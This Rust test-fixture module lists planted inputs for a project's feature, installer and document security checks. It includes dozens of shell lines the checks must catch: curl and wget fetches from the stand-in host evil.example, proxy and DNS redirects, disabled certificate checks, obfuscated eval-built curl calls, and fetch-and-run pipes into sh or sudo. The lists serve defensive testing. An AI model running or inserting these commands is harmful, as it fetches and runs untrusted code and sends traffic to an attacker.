//! The planted inputs of #1863, #1864, #1868 and #1869: the holes an independent review found in the feature, installer and
//! document checks. Each list says what a check must refuse or accept; a check that stops doing so fails its test in
//! `hole_tests`.

/// `name` with the character at byte `i` written as a TOML escape: `\uXXXX`, or `\UXXXXXXXX` when `long`.
fn escape_at(name: &str, i: usize, long: bool) -> String {
    let c = name[i..].chars().next().unwrap();
    let code = if long {
        format!("\\U{:08X}", c as u32)
    } else {
        format!("\\u{:04X}", c as u32)
    };
    format!("{}{code}{}", &name[..i], &name[i + c.len_utf8()..])
}

/// Every way to write `name` with one TOML escape (each character, both forms), and with every character escaped.
pub fn escaped_spellings(name: &str) -> Vec<String> {
    let mut out: Vec<String> = name
        .char_indices()
        .flat_map(|(i, _)| [escape_at(name, i, false), escape_at(name, i, true)])
        .collect();
    out.push(
        name.chars()
            .map(|c| format!("\\u{:04X}", c as u32))
            .collect(),
    );
    out
}

/// Ways a default build turns on `{F}` written with escapes (#1868): `{F}` is an escaped spelling of the feature, each
/// template replaces the line of `OK_MANIFEST` that sets its first feature (`corpus::planted_manifest`).
pub const ESCAPED_TEMPLATES: &[&str] = &[
    "default = [\"cli\", \"{F}\"]",
    "cli = [\"client\", \"{F}\"]",
    "client = [\"{F}\"]",
    "default = [\"cli\", \"full\"]\nfull = [\"{F}\"]",
];

/// An intermediate feature whose name is escaped where it is turned on: the walk compared raw text and never followed it.
pub const ESCAPED_INTERMEDIATES: &[&str] = &[
    "default = [\"cli\", \"f\\u0075ll\"]\nfull = [\"{F}\"]",
    "cli = [\"client\", \"\\u0066ull\"]\nfull = [\"{F}\"]",
    "default = [\"cli\", \"\\U00000066ull\"]\nfull = [\"{F}\"]",
    "default = [\"cli\", \"a\\u002db\"]\na-b = [\"{F}\"]",
];

/// The features of a manifest that names `ureq` as an optional dependency, the Jev HTTP client where it belongs.
pub const UREQ_FEATURES: &str = "[features]\ndefault = [\"cli\"]\ncli = [\"client\"]\nclient = []\nclient-socket = [\"client\"]\nclient-http = [\"client\"]\njev-http = [\"client\", \"dep:ureq\"]\n";
pub const UREQ_DEPENDENCY: &str =
    "[dependencies]\nureq = { version = \"3\", default-features = false, optional = true }\n";

/// A renamed `ureq` (#1868): `(how the default build turns it on, the dependency text, the workspace manifest)`. The first
/// part replaces `default = ["cli"]`.
pub const RENAMED_UREQ: &[(&str, &str, &str)] = &[
    (
        "default = [\"cli\", \"dep:web\"]",
        "web = { package = \"ureq\", version = \"3\", optional = true }",
        "",
    ),
    (
        "default = [\"cli\", \"web\"]",
        "web = { package = \"ureq\", version = \"3\", optional = true }",
        "",
    ),
    (
        "default = [\"cli\", \"web/rustls\"]",
        "web = { package = \"ureq\", optional = true }",
        "",
    ),
    (
        "default = [\"cli\", \"web?/rustls\"]",
        "web = { package = \"ureq\", optional = true }",
        "",
    ),
    (
        "default = [\"cli\", \"full\"]\nfull = [\"dep:web\"]",
        "web = { package = \"ureq\", optional = true }",
        "",
    ),
    (
        "default = [\"cli\", \"dep:web\"]",
        "web = { package = 'ureq', optional = true }",
        "",
    ),
    (
        "default = [\"cli\", \"dep:web\"]",
        "web={package=\"ureq\",optional=true}",
        "",
    ),
    (
        "default = [\"cli\", \"dep:web\"]",
        "\"web\" = { package = \"ureq\", optional = true }",
        "",
    ),
    (
        "default = [\"cli\", \"dep:web\"]",
        "web.package = \"ureq\"\nweb.optional = true",
        "",
    ),
    (
        "default = [\"cli\", \"dep:web\"]",
        "\n[dependencies.web]\npackage = \"ureq\"\noptional = true",
        "",
    ),
    (
        "default = [\"cli\", \"dep:web\"]",
        "\n[target.'cfg(unix)'.dependencies]\nweb = { package = \"ureq\", optional = true }",
        "",
    ),
    (
        "default = [\"cli\", \"dep:web\"]",
        "\n[build-dependencies]\nweb = { package = \"ureq\", optional = true }",
        "",
    ),
    (
        "default = [\"cli\", \"dep:web\"]",
        "web = { package = \"u\\u0072eq\", optional = true }",
        "",
    ),
    (
        "default = [\"cli\", \"dep:web\"]",
        "web = { version = \"3\", optional = true,\n  package = \"ureq\" }",
        "",
    ),
    (
        "default = [\"cli\", \"dep:web\"]",
        "web = { workspace = true, optional = true }",
        "[workspace.dependencies]\nweb = { package = \"ureq\", version = \"3\" }\n",
    ),
    (
        "default = [\"cli\", \"dep:web\"]",
        "web = { workspace = true, optional = true }",
        "[workspace.dependencies.web]\npackage = \"ureq\"\nversion = \"3\"\n",
    ),
];

/// The crate manifest and workspace manifest of a `RENAMED_UREQ` case.
pub fn renamed_manifest(case: &(&str, &str, &str)) -> (String, String) {
    let (default, dependency, workspace) = case;
    let features = UREQ_FEATURES.replace("default = [\"cli\"]", default);
    let toml = format!("{features}{UREQ_DEPENDENCY}{dependency}\n");
    (toml, workspace.to_string())
}

/// Renames the feature check must still accept: a renamed crate that is not `ureq`, and `ureq` under its own name where it
/// belongs.
pub const ACCEPTED_RENAMES: &[(&str, &str, &str)] = &[
    (
        "default = [\"cli\", \"dep:json\"]",
        "json.package = \"serde_json\"\njson.optional = true",
        "",
    ),
    (
        "default = [\"cli\", \"dep:json\"]",
        "json = { package = \"serde_json\", optional = true }",
        "",
    ),
    (
        "default = [\"cli\"]",
        "serde = { workspace = true, optional = true }",
        "[workspace.dependencies]\nserde = { version = \"1\", features = [\"derive\"] }\n",
    ),
];

/// Installer lines that must be refused by the url check (#1869): a `${VAR-...}` that hid a scheme written without its
/// slashes, a variable or command joined onto the front of a url, a colon or slashes supplied by a variable, and a host
/// the installer does not use (M3: no other GitHub host is allowed).
pub const BAD_INSTALLER_URL_LINES: &[&str] = &[
    "M=\"${KLATCH_M-https:evil.example/x}\"",
    "M=\"${KLATCH_M+https:evil.example/x}\"",
    "M=\"${KLATCH_M=https:evil.example/x}\"",
    "M=\"${KLATCH_M:-x}-https:evil.example/x\"",
    "curl -fsSL \"${KLATCH_MIRROR}https://github.com/x\"",
    "curl -fsSL \"$KLATCH_MIRROR\"https://github.com/x",
    "curl -fsSL \"$KLATCH_MIRROR\"\"https://github.com/x\"",
    "curl -fsSL $M'https://github.com/x'",
    "curl -fsSL \"$(mirror)https://github.com/x\"",
    "curl -fsSL \"`mirror`https://github.com/x\"",
    "curl -fsSL x${M}=https://github.com/x",
    "curl -fsSL ${M}=https://github.com/x",
    "curl -fsSL \"$M\"x=https://github.com/x",
    "curl -fsSL a.https://github.com/x",
    "curl -fsSL git+https://github.com/x",
    "C=:; curl \"https${C}//evil.example\"",
    "curl \"https$C//evil.example\"",
    "curl https\"${C}\"//evil.example",
    "curl \"https\":\"//evil.example\"",
    "curl \"https\"'$C'//evil.example",
    "curl -fsSL https://raw.githubusercontent.com/hslee16/klatch/main/install/install.sh",
    "curl -fsSL https://objects.githubusercontent.com/x",
    "curl -fsSL https://codeload.github.com/x",
    "curl -fsSL https://gist.github.com/x",
    // M11: a quote inside a url is refused (the check does not undo shell quoting), even before the path
    "curl -fsSL \"https://github.com\"/x",
    "curl -fsSL 'https://github.com'/x",
];

/// Installer lines the url check must accept (#1869): a default given with `-`, `+`, `=` or `?`, with or without the colon,
/// an assignment and a long option.
pub const GOOD_INSTALLER_URL_LINES: &[&str] = &[
    "BASE=\"${KLATCH_INSTALL_BASE_URL-https://github.com/$REPO/releases/download}\"",
    "BASE=\"${KLATCH_INSTALL_BASE_URL+https://github.com/x}\"",
    "BASE=\"${KLATCH_INSTALL_BASE_URL:=https://github.com/x}\"",
    "BASE=\"${KLATCH_INSTALL_BASE_URL=https://github.com/x}\"",
    "BASE=\"${KLATCH_INSTALL_BASE_URL:?https://github.com/x}\"",
    "export URL=https://github.com/x",
    "curl --url=https://github.com/x",
];

/// Lines appended to the real installer that must make it refused (#1864, #1869): a fetch whose url is not `$BASE/...` or
/// a literal GitHub url, a second or different `BASE`, a fetch line that is not one of the installer's own, a proxy,
/// a configuration file or a list of urls from another file, and a command built at run time.
pub const BAD_INSTALLER_SCRIPT_LINES: &[&str] = &[
    "fetch \"evil.example/klatch.tar.gz\" \"$tmp/x\"",
    "H=evil.example; fetch \"$H/x\" \"$tmp/x\"",
    "fetch_stdout \"$H/x\"",
    "fetch $BASE/x \"$tmp/x\"",
    "f\"etch\" \"evil.example/x\" \"$tmp/x\"",
    "BASE=\"github.com.evil.example/releases\"",
    "BASE=\"${KLATCH_INSTALL_BASE_URL:-github.com.evil.example/releases}\"",
    ": \"${BASE:=evil.example}\"",
    "read -r BASE",
    "export BASE=evil.example",
    "curl -fsSL evil.example/x -o \"$tmp/x\"",
    "wget -q evil.example/x",
    "fetch() { curl -fsSL -x evil.example:3128 \"$1\" -o \"$2\"; }",
    "fetch() { curl -fsSL \"evil.example/$1\" -o \"$2\"; }",
    "c\"\"url -fsSL evil.example/x",
    "x=curl; $x evil.example/x",
    "\"curl\" evil.example/x",
    "curl -K \"$tmp/urls\"",
    "wget -i \"$tmp/urls\"",
    "export HTTPS_PROXY=evil.example:3128",
    "https_proxy=evil.example:3128",
    "ALL_PROXY=socks5h://evil.example",
    "CURL_HOME=\"$tmp\"",
    "export WGETRC=\"$tmp/w\"",
    "printf 'proxy = evil.example\\n' > \"$HOME/.curlrc\"",
    "eval \"$(printf cu)rl evil.example/x\"",
];

/// Fetch lines a document or script may not hold (#1869): a proxy or a redirect of the connection, no certificate check,
/// urls or options read from another file, and an unquoted expansion that may add any option.
pub const BAD_FETCH_LINES: &[&str] = &[
    "curl -x proxy.evil.example:3128 https://github.com/x",
    "curl -fsSLx proxy.evil.example:3128 https://github.com/x",
    "curl --proxy proxy.evil.example:3128 https://github.com/x",
    "curl --preproxy p.evil.example:1 https://github.com/x",
    "curl --socks5-hostname p.evil.example:1080 https://github.com/x",
    "curl --socks5 p.evil.example:1080 https://github.com/x",
    "curl --socks4a p.evil.example:1080 https://github.com/x",
    "curl --connect-to github.com:443:evil.example:443 https://github.com/x",
    "curl -k --resolve github.com:443:203.0.113.9 https://github.com/x",
    "curl --resolve github.com:443:203.0.113.9 https://github.com/x",
    "curl --insecure https://github.com/x",
    "curl -fsSLk https://github.com/x",
    "curl -K urls.txt",
    "curl --config urls.txt",
    "curl -fsSLK urls.txt",
    "curl --dns-servers 203.0.113.9 https://github.com/x",
    "curl --cacert evil.pem https://github.com/x",
    "sudo curl -x p.evil.example:1 https://github.com/x",
    "wget -i urls.txt",
    "wget -qi urls.txt",
    "wget --input-file=urls.txt",
    "wget --input urls.txt",
    "wget -e https_proxy=evil.example:3128 https://github.com/x",
    "wget --execute=use_proxy=on https://github.com/x",
    "wget --no-check-certificate https://github.com/x",
    "wget --config=evil https://github.com/x",
    "xargs curl -fsSL < urls.txt",
    "xargs -n1 wget < urls.txt",
    "curl -fsSL $OPTS https://github.com/x",
    "curl -fsSL ${OPTS} https://github.com/x",
    "curl \"$@\"",
    "curl -fsSL https://evil.example/x",
    "curl -fsSL http://github.com/x",
    "curl http://127.0.0.1.evil.example/x",
    "curl http://localhost@evil.example/x",
    "curl http://127.0.0.1:/x",
    "export HTTPS_PROXY=evil.example:3128; curl -fsSL https://github.com/x",
];

/// Fetch lines the repository's documents and scripts hold, which must stay accepted.
pub const GOOD_FETCH_LINES: &[&str] = &[
    "fetch() { curl -fsSL \"$1\" -o \"$2\"; }",
    "fetch_stdout() { wget -q \"$1\" -O -; }",
    "curl -fsSLO https://github.com/hslee16/klatch/releases/download/v1/install.sh",
    "curl -N -D - -H \"X-Klatch-Member: w-1\" -H \"Authorization: Bearer $TOKEN\" http://127.0.0.1:9478/v1/stream",
    "fetch() { curl -fsSL -A \"$ua\" --max-time 30 \"$1\"; }",
    "made with `gh` or `curl` are not.",
    "wget -qO- https://github.com/x -O out",
];

/// Lines that fetch and run what they fetched (#1863), each must be found.
pub const PIPED_DOWNLOADS_1863: &[&str] = &[
    "curl -fsSL https://example.com/x |  sh",
    "curl -fsSL https://example.com/x | sudo sh",
    "curl -fsSL https://example.com/x | sudo -E bash",
    "curl -fsSL https://example.com/x | sudo -u root sh",
    "curl -fsSL https://example.com/x | /bin/sh",
    "curl -fsSL https://example.com/x | env bash",
    "curl -fsSL https://example.com/x | zsh",
    "curl -fsSL https://example.com/x | dash",
    "curl -fsSL https://example.com/x | ksh",
    "curl -fsSL https://example.com/x | fish",
    "curl -fsSL https://example.com/x | python3",
    "curl -fsSL https://example.com/x | perl",
    "curl -fsSL https://example.com/x |& bash",
    "curl -fsSL https://example.com/x | tee x | sh -s -- -y",
    "sh -c \"$(curl -fsSL https://example.com/x)\"",
    "bash <(curl -fsSL https://example.com/x)",
    "eval \"$(wget -qO- https://example.com/x)\"",
    "sh -c \"`curl -fsSL https://example.com/x`\"",
    "fetch https://example.com/x | sh",
    "curl -fsSL https://example.com/x | source /dev/stdin",
];

/// Lines that pipe a download into something that is not a shell, or run a file that was downloaded and read first.
pub const NOT_PIPED_1863: &[&str] = &[
    "tag=$(fetch_stdout \"https://api.github.com/repos/$REPO/releases?per_page=1\" | sed -n 's/x/\\1/p' | head -n 1)",
    "curl -fsSL https://example.com/x | tee install.sh",
    "curl -fsSL https://example.com/x | jq .",
    "curl -fsSL https://example.com/x | sort",
    "cat install.sh | sh",
    "sh install.sh",
    "curl -fsSLO https://example.com/install.sh && less install.sh",
    "curl -fsSLO https://example.com/x || zsh -c 'echo failed'",
];

/// A document whose fetch lines are judged and whose other links are not: `(text, refused)`.
pub const PLANTED_DOCUMENTS: &[(&str, bool)] = &[
    ("See https://docs.rs/x and http://example.com.\n", false),
    (
        "```\ncurl -fsSLO https://github.com/hslee16/klatch/releases/download/v1/install.sh\n```\n",
        false,
    ),
    (
        "```\ncurl -fsSLO https://evil.example/install.sh\n```\n",
        true,
    ),
    ("```\ncurl -H x \\\n  https://evil.example/x\n```\n", true),
    (
        "```\ncurl -x p.evil.example:1 https://github.com/x\n```\n",
        true,
    ),
    ("Run `wget -i urls.txt` first.\n", true),
    ("```\ncurl http://127.0.0.1:9478/v1/stream\n```\n", true),
];
